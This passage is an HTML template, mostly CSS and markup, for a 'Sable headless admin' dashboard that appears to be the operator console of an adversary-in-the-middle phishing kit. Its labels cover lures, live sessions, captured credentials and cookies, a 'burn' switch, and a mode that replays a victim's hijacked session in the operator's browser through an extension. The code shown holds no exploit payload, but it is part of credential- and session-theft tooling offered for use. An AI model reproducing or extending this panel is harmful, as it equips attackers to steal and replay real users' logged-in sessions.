  --mono:ui-monospace,SFMono-Regular,"SF Mono",Menlo,Consolas,monospace;
  --sans:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Inter,"Helvetica Neue",sans-serif;
}
html[data-theme="light"]{
  --bg:#f4f6fb; --bg-2:#eef1f8; --panel:#ffffff; --panel-2:#f6f8fc; --panel-3:#eef2fa;
  --line:rgba(15,23,42,.08); --line-2:rgba(15,23,42,.13); --line-3:rgba(15,23,42,.22);
  --text:#0e1420; --text-2:#4a5568; --text-3:#8892a4;
  --ok:#0f9d63; --warn:#b4700a; --bad:#d93a52; --ready:#12b76a;
  --shadow:0 1px 2px rgba(16,24,40,.06), 0 10px 26px -14px rgba(16,24,40,.28);
  --shadow-lg:0 30px 70px -24px rgba(16,24,40,.35);
  --inset:inset 0 1px 0 rgba(255,255,255,.7);
}
*{box-sizing:border-box}
html,body{height:100%}
body{margin:0;background:var(--bg);color:var(--text);font:14px/1.55 var(--sans);-webkit-font-smoothing:antialiased;text-rendering:optimizeLegibility;overflow:hidden}
body::before{content:"";position:fixed;inset:0;pointer-events:none;z-index:0;
  background:
   radial-gradient(900px 500px at 12% -8%, rgba(109,140,255,.14), transparent 60%),
   radial-gradient(800px 520px at 100% 0%, rgba(154,107,255,.10), transparent 55%),
   linear-gradient(var(--bg),var(--bg-2))}
a{color:var(--brand);text-decoration:none}
::selection{background:var(--ring)}
::-webkit-scrollbar{width:11px;height:11px}
::-webkit-scrollbar-track{background:transparent}
::-webkit-scrollbar-thumb{background:var(--line-2);border:3px solid transparent;background-clip:padding-box;border-radius:20px}
::-webkit-scrollbar-thumb:hover{background:var(--line-3);background-clip:padding-box}
.i{display:block;flex:0 0 auto}

.app{position:relative;display:grid;grid-template-columns:250px 1fr;grid-template-rows:minmax(0,1fr);height:100vh}
/* ---------------- sidebar ---------------- */
.sidebar{display:flex;flex-direction:column;gap:4px;padding:16px 14px;border-right:1px solid var(--line);background:linear-gradient(180deg,color-mix(in oklab,var(--panel) 92%,transparent),color-mix(in oklab,var(--panel) 70%,transparent));backdrop-filter:blur(14px)}
.brand{display:flex;align-items:center;gap:11px;padding:6px 6px 14px}
.logo{width:34px;height:34px;border-radius:11px;display:grid;place-items:center;color:#fff;font-weight:800;font-size:16px;
  background:linear-gradient(140deg,var(--brand),var(--brand-2));box-shadow:0 6px 18px -6px var(--brand),var(--inset)}
.brand b{font-size:14.5px;letter-spacing:-.01em;display:block}
.brand small{font-size:11px;color:var(--text-3)}
.domain-chip{display:flex;align-items:center;gap:9px;margin:2px 2px 14px;padding:9px 11px;border:1px solid var(--line);border-radius:var(--r-sm);background:var(--panel-2);box-shadow:var(--inset)}
.domain-chip .dot{width:7px;height:7px;border-radius:50%;background:var(--ok);box-shadow:0 0 0 3px color-mix(in oklab,var(--ok) 22%,transparent)}
.domain-chip .t{font-size:12px;font-family:var(--mono);overflow:hidden;text-overflow:ellipsis;white-space:nowrap;color:var(--text-2)}
.nav-label{font-size:10.5px;letter-spacing:.09em;text-transform:uppercase;color:var(--text-3);padding:10px 10px 5px}
nav{display:flex;flex-direction:column;gap:2px}
nav a{position:relative;display:flex;align-items:center;gap:11px;padding:9px 11px;border-radius:var(--r-sm);color:var(--text-2);font-weight:500;font-size:13.5px;transition:color .16s,background .16s,transform .08s}
nav a:hover{color:var(--text);background:color-mix(in oklab,var(--panel-3) 70%,transparent)}
nav a:active{transform:scale(.985)}
nav a.active{color:var(--text);background:linear-gradient(90deg,color-mix(in oklab,var(--brand) 20%,transparent),color-mix(in oklab,var(--brand) 4%,transparent))}
nav a.active::before{content:"";position:absolute;left:-14px;top:50%;transform:translateY(-50%);width:3px;height:20px;border-radius:0 3px 3px 0;background:linear-gradient(var(--brand),var(--brand-2))}
nav a .n{margin-left:auto;font-size:11px;font-variant-numeric:tabular-nums;background:var(--panel-3);color:var(--text-2);border:1px solid var(--line);border-radius:20px;padding:0 8px;min-width:22px;text-align:center}
.side-foot{margin-top:auto;padding:12px 8px 4px;border-top:1px solid var(--line);display:flex;flex-direction:column;gap:9px;font-size:11.5px;color:var(--text-3)}
.side-foot .row{display:flex;align-items:center;gap:8px}
.themebtn{display:flex;align-items:center;justify-content:space-between;gap:8px;padding:8px 10px;border:1px solid var(--line);border-radius:var(--r-sm);background:var(--panel-2);color:var(--text-2);cursor:pointer;font-size:12px}
.themebtn:hover{border-color:var(--line-2);color:var(--text)}
/* ---------------- topbar ---------------- */
main{display:flex;flex-direction:column;min-width:0;min-height:0}
.topbar{display:flex;align-items:center;gap:12px;padding:14px 22px;border-bottom:1px solid var(--line);position:sticky;top:0;z-index:6;
  background:color-mix(in oklab,var(--bg) 72%,transparent);backdrop-filter:blur(16px) saturate(1.2)}
.topbar h1{font-size:17px;margin:0;letter-spacing:-.015em;font-weight:650}
.topbar .sub{font-size:12px;color:var(--text-3);margin-top:1px}
.spacer{flex:1}
.modebtn{display:flex;align-items:center;gap:2px;padding:3px;border:1px solid var(--line);border-radius:11px;background:var(--panel-2)}
.modebtn button{border:0;background:transparent;color:var(--text-3);font:inherit;font-size:11.5px;font-weight:600;padding:6px 10px;border-radius:8px;cursor:pointer;transition:.15s;white-space:nowrap}
.modebtn button:hover{color:var(--text)}
.modebtn button.on{background:color-mix(in oklab,var(--brand) 22%,transparent);color:var(--text)}
.searchbox{display:flex;align-items:center;gap:9px;padding:8px 12px;border:1px solid var(--line);border-radius:11px;background:var(--panel-2);width:290px;transition:border-color .15s,box-shadow .15s,width .2s}
.searchbox:focus-within{border-color:var(--ring);box-shadow:0 0 0 4px color-mix(in oklab,var(--brand) 16%,transparent)}
.searchbox input{flex:1;border:0;background:transparent;color:var(--text);font-size:13px;outline:none;min-width:0}
.searchbox .kbd{font-size:10.5px;color:var(--text-3);border:1px solid var(--line-2);border-radius:6px;padding:1px 6px;font-family:var(--mono)}
.iconbtn{display:grid;place-items:center;width:36px;height:36px;border:1px solid var(--line);border-radius:11px;background:var(--panel-2);color:var(--text-2);cursor:pointer;transition:.15s}
.iconbtn:hover{color:var(--text);border-color:var(--line-2);background:var(--panel-3)}
.iconbtn.on{color:var(--brand);border-color:var(--ring);background:color-mix(in oklab,var(--brand) 12%,transparent)}
.avatar{display:grid;place-items:center;width:36px;height:36px;border-radius:11px;font-weight:700;font-size:12.5px;color:#fff;cursor:pointer;
  background:linear-gradient(140deg,var(--brand),var(--brand-2));box-shadow:var(--inset)}
.avatar:hover{filter:brightness(1.08)}
/* ---------------- content ---------------- */
.content{flex:1;min-height:0;overflow-y:auto;overflow-x:hidden;overscroll-behavior:contain;padding:22px 24px 60px}
.view{display:flex;flex-direction:column;gap:18px;max-width:1500px;min-width:0;margin:0 auto;animation:viewIn .34s cubic-bezier(.22,.61,.36,1)}
@keyframes viewIn{from{opacity:0;transform:translateY(9px)}to{opacity:1;transform:none}}
.grid{display:grid;gap:16px}
.kpis{grid-template-columns:repeat(auto-fit,minmax(180px,1fr))}
.ovhead{display:flex;align-items:center;gap:10px;flex-wrap:wrap;padding:2px 2px 4px}
.ovhead-l{display:flex;align-items:center;gap:8px;min-width:0}
.ovhead-l b{font-family:var(--mono);font-size:13px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.ovhead-r{display:flex;gap:8px;margin-left:auto;flex-wrap:wrap}
.ovnote{padding:2px 4px 0}
.card{background:linear-gradient(180deg,color-mix(in oklab,var(--panel) 96%,transparent),var(--panel));border:1px solid var(--line);border-radius:var(--r);padding:16px;box-shadow:var(--shadow),var(--inset);transition:transform .18s,border-color .18s}
.card:hover{transform:translateY(-2px);border-color:var(--line-2)}
.kpi{display:flex;flex-direction:column;gap:12px}
.kpi .top{display:flex;align-items:center;justify-content:space-between}
.kpi .ic{width:34px;height:34px;border-radius:10px;display:grid;place-items:center;color:var(--brand);background:color-mix(in oklab,var(--brand) 13%,transparent);border:1px solid color-mix(in oklab,var(--brand) 26%,transparent)}
.kpi .ic.ok{color:var(--ok);background:color-mix(in oklab,var(--ok) 13%,transparent);border-color:color-mix(in oklab,var(--ok) 26%,transparent)}
.kpi .ic.warn{color:var(--warn);background:color-mix(in oklab,var(--warn) 13%,transparent);border-color:color-mix(in oklab,var(--warn) 26%,transparent)}
.kpi .lab{font-size:11.5px;color:var(--text-3);text-transform:uppercase;letter-spacing:.05em}
.kpi .val{font-size:27px;font-weight:700;letter-spacing:-.02em;font-variant-numeric:tabular-nums;line-height:1.05}
.kpi .val small{font-size:13px;color:var(--text-3);font-weight:500}
.panel{background:linear-gradient(180deg,color-mix(in oklab,var(--panel) 96%,transparent),var(--panel));border:1px solid var(--line);border-radius:var(--r);box-shadow:var(--shadow),var(--inset);overflow:hidden}
.panel>.ph{display:flex;align-items:center;gap:11px;padding:13px 16px;border-bottom:1px solid var(--line)}
.panel>.ph h2{font-size:13.5px;margin:0;font-weight:650;letter-spacing:-.01em}
.panel>.ph .ic{color:var(--text-3)}
.panel>.pb{padding:0}
.panel .pad{padding:16px}
.split{display:grid;grid-template-columns:1.35fr 1fr;gap:16px}
@media(max-width:1080px){.split{grid-template-columns:1fr}}
table{border-collapse:collapse;width:100%;table-layout:auto}
th,td{text-align:left;padding:9px 12px;border-bottom:1px solid var(--line);font-size:13px;vertical-align:middle;min-width:0;overflow-wrap:anywhere}
th{color:var(--text-3);font-size:10.5px;text-transform:uppercase;letter-spacing:.06em;font-weight:600;position:sticky;top:0;z-index:2;background:color-mix(in oklab,var(--panel) 94%,transparent);backdrop-filter:blur(8px)}
tbody tr{transition:background .12s}
tbody tr:hover{background:color-mix(in oklab,var(--panel-3) 55%,transparent)}
tbody tr.child td{background:color-mix(in oklab,var(--panel-2) 60%,transparent)}
tbody tr.child td:first-child{box-shadow:none}
tbody tr.click{cursor:pointer}
tbody tr.ready td:first-child{box-shadow:inset 3px 0 0 var(--ready)}
tbody tr.creds:not(.ready) td:first-child{box-shadow:inset 3px 0 0 var(--ok)}
td .actions{display:flex;gap:6px;justify-content:flex-end;flex-wrap:wrap;opacity:1;transition:opacity .15s}
tr:hover td .actions{opacity:1}
.scroll{max-height:calc(100vh - 270px);overflow:auto}
.mono{font-family:var(--mono);font-variant-ligatures:none;font-size:12px}
.tnum{font-variant-numeric:tabular-nums}
.dim{color:var(--text-3)} .dim2{color:var(--text-2)}
.tiny{font-size:11.5px}
.badge{display:inline-flex;align-items:center;gap:5px;font-size:10.5px;font-weight:600;letter-spacing:.02em;background:var(--panel-3);border:1px solid var(--line-2);border-radius:7px;padding:2px 8px;color:var(--text-2)}
.badge.ready{color:#062;background:color-mix(in oklab,var(--ready) 88%,white);border-color:transparent;color:#052e1c}
.badge.ok{color:var(--ok);border-color:color-mix(in oklab,var(--ok) 30%,transparent);background:color-mix(in oklab,var(--ok) 11%,transparent)}
.badge.warn{color:var(--warn);border-color:color-mix(in oklab,var(--warn) 30%,transparent);background:color-mix(in oklab,var(--warn) 11%,transparent)}
.badge.bad{color:var(--bad);border-color:color-mix(in oklab,var(--bad) 30%,transparent);background:color-mix(in oklab,var(--bad) 11%,transparent)}
.badge.dim{color:var(--text-3)}
.avatar-sm{width:26px;height:26px;border-radius:8px;display:grid;place-items:center;font-size:10.5px;font-weight:700;color:#fff}
.btn{display:inline-flex;align-items:center;gap:7px;border:1px solid transparent;border-radius:10px;padding:8px 13px;font-size:12.5px;font-weight:600;cursor:pointer;color:var(--brand-ink);
  background:linear-gradient(140deg,var(--brand),var(--brand-2));box-shadow:0 6px 16px -8px var(--brand),var(--inset);transition:.15s}
.btn:hover{filter:brightness(1.07);transform:translateY(-1px)}
.btn:active{transform:translateY(0) scale(.985)}
.btn.sm{padding:5px 10px;font-size:11.5px;border-radius:9px}
.btn.ghost{background:var(--panel-2);color:var(--text-2);border-color:var(--line);box-shadow:var(--inset)}
.btn.ghost:hover{color:var(--text);border-color:var(--line-2);filter:none;background:var(--panel-3)}
.btn.danger{background:color-mix(in oklab,var(--bad) 16%,var(--panel));color:var(--bad);border-color:color-mix(in oklab,var(--bad) 34%,transparent);box-shadow:none}
.btn.icon{padding:7px;width:32px;height:32px;justify-content:center}
.btn:disabled{opacity:.5;cursor:not-allowed;transform:none}
.tools{display:flex;gap:10px;align-items:center;flex-wrap:wrap}
.field{display:flex;flex-direction:column;gap:6px}
.field label{font-size:10.5px;color:var(--text-3);text-transform:uppercase;letter-spacing:.05em;font-weight:600}
input,select{background:var(--panel-2);border:1px solid var(--line-2);color:var(--text);border-radius:10px;padding:8px 11px;font-size:13px;font-family:var(--sans);transition:border-color .15s,box-shadow .15s}
input:focus,select:focus{outline:none;border-color:var(--ring);box-shadow:0 0 0 4px color-mix(in oklab,var(--brand) 15%,transparent)}
select{cursor:pointer;appearance:none;padding-right:30px;background-image:linear-gradient(45deg,transparent 50%,var(--text-3) 50%),linear-gradient(135deg,var(--text-3) 50%,transparent 50%);background-position:calc(100% - 16px) 50%,calc(100% - 11px) 50%;background-size:5px 5px,5px 5px;background-repeat:no-repeat}
.chk{display:inline-flex;align-items:center;gap:8px;font-size:12.5px;color:var(--text-2);cursor:pointer;user-select:none}
.chk input{appearance:none;width:34px;height:19px;border-radius:20px;background:var(--panel-3);border:1px solid var(--line-2);position:relative;transition:.18s;cursor:pointer;padding:0}
.chk input::after{content:"";position:absolute;top:2px;left:2px;width:13px;height:13px;border-radius:50%;background:var(--text-2);transition:.18s}
.chk input:checked{background:color-mix(in oklab,var(--ok) 40%,var(--panel-2));border-color:color-mix(in oklab,var(--ok) 50%,transparent)}
.chk input:checked::after{left:17px;background:var(--ok)}
code{background:var(--panel-3);border:1px solid var(--line);border-radius:6px;padding:1px 6px;font-family:var(--mono);font-size:12px}
.kv{display:grid;grid-template-columns:max-content minmax(0,1fr);gap:4px 18px;font-size:12.5px}
.kv .k{color:var(--text-3)}
.kv .v{font-variant-numeric:tabular-nums}
.empty{display:flex;flex-direction:column;align-items:center;gap:10px;padding:42px 20px;color:var(--text-3);text-align:center}
.empty .ic{width:46px;height:46px;border-radius:14px;display:grid;place-items:center;color:var(--text-3);background:var(--panel-3);border:1px solid var(--line)}
.skel{background:linear-gradient(90deg,var(--panel-2) 25%,var(--panel-3) 37%,var(--panel-2) 63%);background-size:400% 100%;animation:sh 1.4s ease infinite;border-radius:8px}
@keyframes sh{0%{background-position:100% 0}100%{background-position:0 0}}
.pill{font-size:11px;border:1px solid var(--line-2);background:var(--panel-2);border-radius:20px;padding:3px 11px;color:var(--text-2);display:inline-flex;align-items:center;gap:6px}
.pill.ok{color:var(--ok);border-color:color-mix(in oklab,var(--ok) 32%,transparent);background:color-mix(in oklab,var(--ok) 10%,transparent)}
.pill.warn{color:var(--warn);border-color:color-mix(in oklab,var(--warn) 32%,transparent);background:color-mix(in oklab,var(--warn) 10%,transparent)}
.pill.bad{color:var(--bad);border-color:color-mix(in oklab,var(--bad) 32%,transparent);background:color-mix(in oklab,var(--bad) 10%,transparent)}
.live-dot{width:7px;height:7px;border-radius:50%;background:var(--ok);box-shadow:0 0 0 0 color-mix(in oklab,var(--ok) 60%,transparent);animation:ping 1.8s infinite}
@keyframes ping{0%{box-shadow:0 0 0 0 color-mix(in oklab,var(--ok) 55%,transparent)}70%{box-shadow:0 0 0 8px transparent}100%{box-shadow:0 0 0 0 transparent}}
.warnline{display:flex;gap:9px;align-items:flex-start;color:var(--warn);font-size:12.5px;padding:9px 11px;border:1px solid color-mix(in oklab,var(--warn) 26%,transparent);background:color-mix(in oklab,var(--warn) 8%,transparent);border-radius:var(--r-sm);margin-top:8px}
.cookie{background:var(--panel-2);border:1px solid var(--line);border-radius:var(--r-sm);padding:9px 11px;margin-bottom:7px;font-family:var(--mono);font-size:11.5px;word-break:break-all;color:var(--text-2);transition:border-color .15s}
.cookie:hover{border-color:var(--line-2)}
.cookie b{color:var(--text)}
/* ---------------- overlays ---------------- */
.scrim{position:fixed;inset:0;background:rgba(4,6,11,.5);opacity:0;pointer-events:none;transition:opacity .25s;z-index:20}
.scrim.show{opacity:1;pointer-events:auto}
.sheet{position:fixed;top:0;right:0;height:100dvh;width:min(580px,95vw);z-index:30;display:flex;flex-direction:column;
  background:linear-gradient(180deg,var(--panel),color-mix(in oklab,var(--panel) 92%,var(--bg)));border-left:1px solid var(--line-2);box-shadow:var(--shadow-lg);
  transform:translateX(103%);transition:transform .32s cubic-bezier(.22,.61,.36,1)}
.sheet.open{transform:none}
.sheet .sh{padding:16px 18px;border-bottom:1px solid var(--line);display:flex;align-items:center;gap:12px}
.sheet .sb{padding:18px;overflow:auto;flex:1;overflow-wrap:anywhere}
.sheet .sf{padding:13px 18px;border-top:1px solid var(--line);display:flex;gap:8px;flex-wrap:wrap;background:var(--panel)}
.tabs{display:flex;gap:4px;padding:4px;background:var(--panel-2);border:1px solid var(--line);border-radius:11px}
.tabs button{border:0;background:transparent;color:var(--text-3);font-size:12.5px;font-weight:600;padding:6px 13px;border-radius:8px;cursor:pointer;transition:.15s}
.tabs button:hover{color:var(--text)}
.tabs button.active{color:var(--text);background:var(--panel-3);box-shadow:var(--inset)}
.sec-h{font-size:10.5px;letter-spacing:.07em;text-transform:uppercase;color:var(--text-3);font-weight:700;margin:20px 0 9px;display:flex;align-items:center;gap:8px}
.sec-h:first-child{margin-top:0}
.modal-wrap{position:fixed;inset:0;z-index:36;display:none;place-items:start center;background:rgba(4,6,11,.6);backdrop-filter:blur(4px);overflow-y:auto;overscroll-behavior:contain;padding:28px 16px 92px}
.modal-wrap.open{display:grid}
.modal{width:min(460px,94vw);background:var(--panel);border:1px solid var(--line-2);border-radius:var(--r-lg);box-shadow:var(--shadow-lg);padding:22px;animation:pop .28s cubic-bezier(.22,.61,.36,1);margin:0 auto}
.modal.wide{width:min(1180px,97vw)}
/* Editor split: settings on the left, live page on the right, so the page is
   beside the fields instead of on top of them. */
.gwgrid{display:grid;grid-template-columns:minmax(320px,1fr) minmax(360px,1.15fr);gap:20px;align-items:start}
@media(max-width:980px){.gwgrid{grid-template-columns:1fr}}
.gwleft{min-width:0}
.gwright{position:sticky;top:0;min-width:0}
.gwframe{position:relative;background:#fff;border:1px solid var(--line-2);border-radius:var(--r);overflow:hidden;height:min(64vh,620px)}
.gwframe .pvstage{position:relative;width:100%;height:100%;overflow:hidden;background:#fff}
.gwframe iframe{position:absolute;left:0;top:0;border:0;background:#fff;transform-origin:top left;box-shadow:0 0 0 1px rgba(0,0,0,.15)}
.gwframe.picking iframe{pointer-events:auto}
.gwframe iframe{pointer-events:none}
.gwframe.dead::after{content:'Page navigated away — press Reload to keep editing';position:absolute;left:0;right:0;bottom:0;padding:7px 10px;font-size:11px;background:#7c2d12;color:#fff;text-align:center}
.gwpvbar{display:flex;align-items:center;gap:8px;color:var(--text-3);font-size:12px;margin-bottom:8px}
.gwpvbar .sp{flex:1}
.pvbtn{border:1px solid var(--line-2);background:var(--panel-2);color:var(--text-2);border-radius:5px;padding:4px 8px;font:inherit;font-size:11px;cursor:pointer}
.pvbtn.on{background:var(--accent);border-color:var(--accent);color:#fff}
@keyframes pop{from{opacity:0;transform:scale(.94) translateY(8px)}to{opacity:1;transform:none}}
.modal h3{margin:0 0 4px;font-size:16px;letter-spacing:-.01em}
.modal .desc{color:var(--text-3);font-size:13px;margin-bottom:16px}
.modal .row{display:flex;gap:9px;justify-content:flex-end;margin-top:18px;position:sticky;bottom:0;background:var(--panel);padding:10px 0 6px;z-index:1;box-shadow:0 -8px 12px -10px rgba(0,0,0,.6)}
.toasts{position:fixed;bottom:22px;right:22px;z-index:40;display:flex;flex-direction:column;gap:10px;align-items:flex-end}
.toast{display:flex;align-items:center;gap:11px;background:color-mix(in oklab,var(--panel) 96%,transparent);border:1px solid var(--line-2);border-radius:var(--r);padding:12px 15px;min-width:260px;max-width:380px;box-shadow:var(--shadow-lg);animation:toastIn .3s cubic-bezier(.22,.61,.36,1)}
@keyframes toastIn{from{opacity:0;transform:translateX(20px) scale(.96)}to{opacity:1;transform:none}}
.toast .ic{width:30px;height:30px;border-radius:9px;display:grid;place-items:center;color:var(--brand);background:color-mix(in oklab,var(--brand) 14%,transparent)}
.toast.ok .ic{color:var(--ok);background:color-mix(in oklab,var(--ok) 14%,transparent)}
.toast.bad .ic{color:var(--bad);background:color-mix(in oklab,var(--bad) 14%,transparent)}
.toast.warn .ic{color:var(--warn);background:color-mix(in oklab,var(--warn) 14%,transparent)}
.toast .msg{font-size:13px} .toast .msg b{display:block;font-size:13px} .toast .msg span{color:var(--text-3);font-size:11.5px}
.cmdk{position:fixed;inset:0;z-index:50;display:none;background:rgba(4,6,11,.55);backdrop-filter:blur(6px);padding-top:13vh}
.cmdk.open{display:block}
.cmdk .box{width:min(620px,94vw);margin:0 auto;background:var(--panel);border:1px solid var(--line-2);border-radius:var(--r-lg);box-shadow:var(--shadow-lg);overflow:hidden;animation:pop .24s cubic-bezier(.22,.61,.36,1)}
.cmdk input{width:100%;border:0;border-bottom:1px solid var(--line);border-radius:0;background:transparent;padding:17px 20px;font-size:15px}
.cmdk input:focus{box-shadow:none}
.cmdk .res{max-height:52vh;overflow:auto;padding:8px}
.cmdk .item{display:flex;align-items:center;gap:12px;padding:10px 13px;border-radius:10px;cursor:pointer;color:var(--text-2)}
.cmdk .item .ic{color:var(--text-3)}
.cmdk .item.active,.cmdk .item:hover{background:var(--panel-3);color:var(--text)}
.cmdk .item .hint{margin-left:auto;font-size:11px;color:var(--text-3)}
.cmdk .grp{font-size:10.5px;text-transform:uppercase;letter-spacing:.07em;color:var(--text-3);padding:9px 13px 4px;font-weight:700}
@media(prefers-reduced-motion:reduce){*{animation-duration:.001ms!important;transition-duration:.001ms!important}}
button,a,tr.click,input,select,label.chk{touch-action:manipulation}
body{-webkit-tap-highlight-color:transparent}
.topbar #menuBtn{display:none}
.side-close{display:none;margin-left:auto}
.topbar{row-gap:8px}
.content{-webkit-overflow-scrolling:touch}

/* ---------------- mobile / tablet ---------------- */
@media(max-width:900px){
  html,body{height:100%}
  .app{grid-template-columns:1fr;height:100dvh}
  .topbar{padding:10px 14px;gap:9px;flex-wrap:wrap}
  .topbar h1{font-size:15.5px}
  .topbar .sub{font-size:11px;white-space:nowrap;overflow:hidden;text-overflow:ellipsis;max-width:62vw}
  .topbar #menuBtn{display:grid}
  .side-close{display:grid}
  .searchbox{order:9;flex:1 1 100%;width:auto}
  .searchbox .kbd{display:none}
  .iconbtn{width:34px;height:34px}
  .avatar{width:34px;height:34px}
  .content{padding:14px 12px 72px}
  .view{gap:14px}
  .kpis{grid-template-columns:repeat(2,minmax(0,1fr));gap:10px}
  .card{padding:13px;border-radius:12px}
  .kpi .val{font-size:22px}
  .kpi .ic{width:30px;height:30px}
  /* wide tables keep their columns but wrap instead of scrolling sideways */
  .scroll{max-height:none;overflow:visible}
  .panel>.pb{overflow-x:hidden;overflow-y:clip;-webkit-overflow-scrolling:touch}
  table{min-width:0}
  th{position:static}
  th,td{padding:9px 10px}
  td .actions{opacity:1;justify-content:flex-start}
  .col-opt{display:none}
  .btn.sm .lbl{display:none}
  .panel>.ph{flex-wrap:wrap;gap:9px}
  .panel>.ph>.pill,.panel>.ph>.spacer{order:9}
  .tabs{width:100%}
  .tabs button{flex:1}
  .sheet{width:100vw;border-left:0}
  .cmdk{padding-top:8vh}
  .cmdk .box{width:96vw}
  .toasts{left:12px;right:12px;bottom:calc(12px + env(safe-area-inset-bottom))}
  .toast{min-width:0;width:100%;max-width:none}
  .modal .box{width:94vw;padding:18px}
  /* sidebar becomes an overlay drawer, above the scrim */
  .sidebar{position:fixed;top:0;left:0;z-index:25;height:100dvh;width:min(280px,84vw);border-right:1px solid var(--line-2);
    background:var(--panel);backdrop-filter:none;overflow-y:auto;
    transform:translateX(-102%);transition:transform .26s cubic-bezier(.22,.61,.36,1);box-shadow:var(--shadow-lg);
    padding-top:calc(14px + env(safe-area-inset-top))}
  .sidebar.open{transform:none}
  .side-foot{padding-bottom:calc(8px + env(safe-area-inset-bottom))}
}
@media(max-width:430px){
  .kpis{grid-template-columns:1fr 1fr}
  .kv{grid-template-columns:1fr;gap:0}
  .kv .k{margin-top:8px}
}
</style></head>
<body>
<div class="app">
  <aside class="sidebar" id="sidebar">
    <div class="brand"><div class="logo">A</div><div><b>Sable</b><small>headless admin</small></div><button class="iconbtn side-close" id="sideClose" title="Close"><span class="ic"></span></button></div>
    <div class="domain-chip"><span class="dot"></span><span class="t">${esc(setup.baseDomain)}</span></div>
    <div class="nav-label">Workspace</div>
    <nav id="nav"></nav>
    <div class="side-foot">
      <div class="row"><span class="pill" id="pillEngine">…</span><span class="pill" id="pillReady">0 ready</span><span class="pill" id="pillBurn" style="display:none">burn</span></div>
      <div id="footInfo">uptime —</div>
      <button class="themebtn" id="themeBtn"><span id="themeLabel">Dark</span><span class="ic" id="themeIcon"></span></button>
    </div>
  </aside>
  <main>
    <header class="topbar">
      <button class="iconbtn" id="menuBtn" title="Menu"><span class="ic"></span></button>
      <div><h1 id="viewTitle">Overview</h1><div class="sub" id="viewSub"></div></div>
      <div class="spacer"></div>
      <div class="modebtn" id="modeBtn" title="Where a replayed session opens: our wrapper (what the victim saw), the real site in an isolated browser, or the real site in your own browser through the extension">
        <button data-mode="proxy">Wrapper</button>
        <button data-mode="origin">Real site</button>
        <button data-mode="ext">Extension</button>
      </div>
      <label class="searchbox"><span class="ic" id="searchIc"></span><input id="globalSearch" placeholder="Search user, host, IP, id…"><span class="kbd">⌘K</span></label>
      <button class="iconbtn" id="pauseBtn" title="Pause auto-refresh"><span class="ic"></span></button>
      <button class="iconbtn" id="refreshBtn" title="Refresh"><span class="ic"></span></button>
      <button class="avatar" id="avatarBtn" title="Credentials">AD</button>
    </header>
    <div class="content" data-keep="content"><div id="view" class="view"></div></div>
  </main>
</div>

<div class="scrim" id="scrim"></div>
<aside class="sheet" id="drawer">
  <div class="sh"><div class="avatar-sm" id="drawerAv">--</div><div><div style="font-weight:650" id="drawerTitle">Session</div><div class="tiny dim" id="drawerSub">—</div></div><div class="spacer"></div><button class="iconbtn" id="drawerClose"><span class="ic"></span></button></div>
  <div class="sb" id="drawerBody"></div>
  <div class="sf" id="drawerFoot"></div>
</aside>

<div class="modal-wrap" id="modal"><div class="modal" id="modalBox"></div></div>
<div class="toasts" id="toasts"></div>
<div class="cmdk" id="cmdk"><div class="box"><input id="cmdkInput" placeholder="Jump to…  (type a command, view, or user)"><div class="res" id="cmdkRes"></div></div></div>

<script>
(function () {
  var BOOT = ${JSON.stringify(boot).replace(/</g, '\\u003c')};

  // ---------------------------------------------------------------- icons
  var P = {
    overview:'<rect x="3" y="3" width="7.5" height="7.5" rx="2"/><rect x="13.5" y="3" width="7.5" height="7.5" rx="2"/><rect x="3" y="13.5" width="7.5" height="7.5" rx="2"/><rect x="13.5" y="13.5" width="7.5" height="7.5" rx="2"/>',
    sessions:'<line x1="8.5" y1="6" x2="21" y2="6"/><line x1="8.5" y1="12" x2="21" y2="12"/><line x1="8.5" y1="18" x2="21" y2="18"/><circle cx="4" cy="6" r="1.3" fill="currentColor" stroke="none"/><circle cx="4" cy="12" r="1.3" fill="currentColor" stroke="none"/><circle cx="4" cy="18" r="1.3" fill="currentColor" stroke="none"/>',
    lures:'<path d="M5 21V4"/><path d="M5 5h12l-2.2 3.8L17 12.6H5z"/>',
    live:'<circle cx="12" cy="12" r="2.6"/><path d="M7.4 7.4a6.5 6.5 0 000 9.2"/><path d="M16.6 7.4a6.5 6.5 0 010 9.2"/><path d="M4.7 4.7a10.4 10.4 0 000 14.6"/><path d="M19.3 4.7a10.4 10.4 0 010 14.6"/>',
    device:'<circle cx="8" cy="14.5" r="4.2"/><path d="M11 11.5l7-7 2.2 2.2-2 2 1.8 1.8-2 2-1.8-1.8"/>',
    logs:'<path d="M6 3h8l4 4v14H6z"/><path d="M14 3v4h4"/><line x1="9" y1="12.5" x2="16" y2="12.5"/><line x1="9" y1="16.5" x2="14" y2="16.5"/>',
    system:'<line x1="4" y1="7.5" x2="20" y2="7.5"/><circle cx="9.5" cy="7.5" r="2.2"/><line x1="4" y1="16.5" x2="20" y2="16.5"/><circle cx="15" cy="16.5" r="2.2"/>',
    search:'<circle cx="11" cy="11" r="7"/><line x1="20.5" y1="20.5" x2="16.4" y2="16.4"/>',
    refresh:'<path d="M20.5 11a8.5 8.5 0 10-2.6 6.2"/><path d="M20.5 4.5V11h-6.3"/>',
    pause:'<line x1="9.5" y1="5" x2="9.5" y2="19"/><line x1="14.5" y1="5" x2="14.5" y2="19"/>',
    play:'<path d="M7.5 5.2l11.5 6.8-11.5 6.8z"/>',
    copy:'<rect x="9" y="9" width="11" height="11" rx="2.5"/><path d="M5.5 15V5.5A2 2 0 017.5 3.5H15"/>',
    link:'<path d="M10 13.5a4 4 0 005.7 0l2.8-2.8a4 4 0 00-5.7-5.7L11.5 6.3"/><path d="M14 10.5a4 4 0 00-5.7 0l-2.8 2.8a4 4 0 005.7 5.7l1.3-1.3"/>',
    save:'<path d="M5 4h11l3 3v13H5z"/><path d="M8 4v5h7V4"/><rect x="8" y="13" width="8" height="6"/>',
    external:'<path d="M14 4h6v6"/><path d="M20 4l-9 9"/><path d="M18.5 14v4.5A1.5 1.5 0 0117 20H5.5A1.5 1.5 0 014 18.5V7A1.5 1.5 0 015.5 5.5H10"/>',
    check:'<path d="M5 12.5l4.5 4.5L19 7"/>',
    x:'<line x1="6" y1="6" x2="18" y2="18"/><line x1="18" y1="6" x2="6" y2="18"/>',
    chevron:'<path d="M9.5 6l6 6-6 6"/>',
    plus:'<line x1="12" y1="5" x2="12" y2="19"/><line x1="5" y1="12" x2="19" y2="12"/>',
    shield:'<path d="M12 3l7 2.8v5.7c0 4-3 7-7 8.5-4-1.5-7-4.5-7-8.5V5.8z"/>',
